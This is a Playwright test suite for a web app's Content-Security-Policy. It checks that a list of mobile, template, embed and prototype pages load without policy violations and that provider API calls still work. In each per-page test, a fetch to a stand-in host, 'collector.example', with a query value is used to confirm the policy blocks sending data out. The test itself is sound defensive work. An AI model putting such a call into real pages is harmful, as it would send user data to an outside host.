import { expect, test } from '@playwright/test';

// Q-013: pages that gained a Content-Security-Policy still work under it, and
// it stops a request to a host they do not use. External hosts are stubbed.
const PAGES = [
  '/mobile/',
  '/mobile/prototype.html',
  '/mobile/standalone.html',
  '/mobile/canvas.html',
  '/mobile/promptlab-mobile.html',
  '/tools.html',
  '/templates/index.html',
  '/prompt-embed.html',
  '/legacy-library-bridge.html',
  '/prototypes/index.html',
  '/prototypes/thread-namer.html',
  '/prototypes/prompt-explorer.html',
  '/prototypes/prompt-library-v2.html',
  '/prototypes/prompt-research.html',
];

async function watch(page) {
  await page.addInitScript(() => {
    window.__cspViolations = [];
    document.addEventListener('securitypolicyviolation', (event) => {
      window.__cspViolations.push(`${event.violatedDirective} ${event.blockedURI}`);
    });
  });
  const requests = [];
  await page.route(/^https:\/\//, async (route) => {
    requests.push(route.request().url());
    await route.abort();
  });
  return requests;
}

const violations = (page) => page.evaluate(() => window.__cspViolations);

for (const path of PAGES) {
  test(`${path} loads with no policy violation and cannot send data to another host`, async ({ page }) => {
    const requests = await watch(page);
    await page.goto(path);
    await page.waitForLoadState('load');
    if (path === '/mobile/standalone.html') await expect(page.locator('#root > *').first()).toBeVisible({ timeout: 12_000 });
    await page.waitForTimeout(300);
    expect(await violations(page)).toEqual([]);

    const outcome = await page.evaluate(() => fetch('https://collector.example/?k=test', { mode: 'no-cors' }).then(() => 'sent', () => 'blocked'));
    expect(outcome).toBe('blocked');
    expect((await violations(page)).join()).toContain('connect-src https://collector.example');
    expect(requests.filter((url) => url.includes('collector.example'))).toEqual([]);
  });
}

test('Mobile, templates, embed and prototype controls work under their policies', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await watch(page);

  await page.goto('/mobile/');
  await expect(page.locator('#root button').first()).toBeVisible();

  await page.goto('/templates/index.html');
  await page.getByRole('button', { name: 'Copy', exact: true }).first().click();
  expect((await page.evaluate(() => navigator.clipboard.readText())).length).toBeGreaterThan(40);
  expect(await violations(page)).toEqual([]);

  await page.goto('/tools.html');
  await page.getByRole('link', { name: /Thread Namer/ }).first().click();
  await expect(page).toHaveURL(/thread-namer\.html$/);
  expect(await violations(page)).toEqual([]);
});

test('Thread Namer can still reach each provider it offers', async ({ page }) => {
  const requests = await watch(page);
  await page.goto('/prototypes/thread-namer.html');
  await page.evaluate(async () => {
    for (const url of ['https://api.anthropic.com/v1/messages', 'https://api.openai.com/v1/chat/completions', 'https://generativelanguage.googleapis.com/v1beta/models/x']) {
      await fetch(url).catch(() => {});
    }
  });
  expect(await violations(page)).toEqual([]);
  expect(requests.filter((url) => !url.includes('fonts.'))).toHaveLength(3);
});
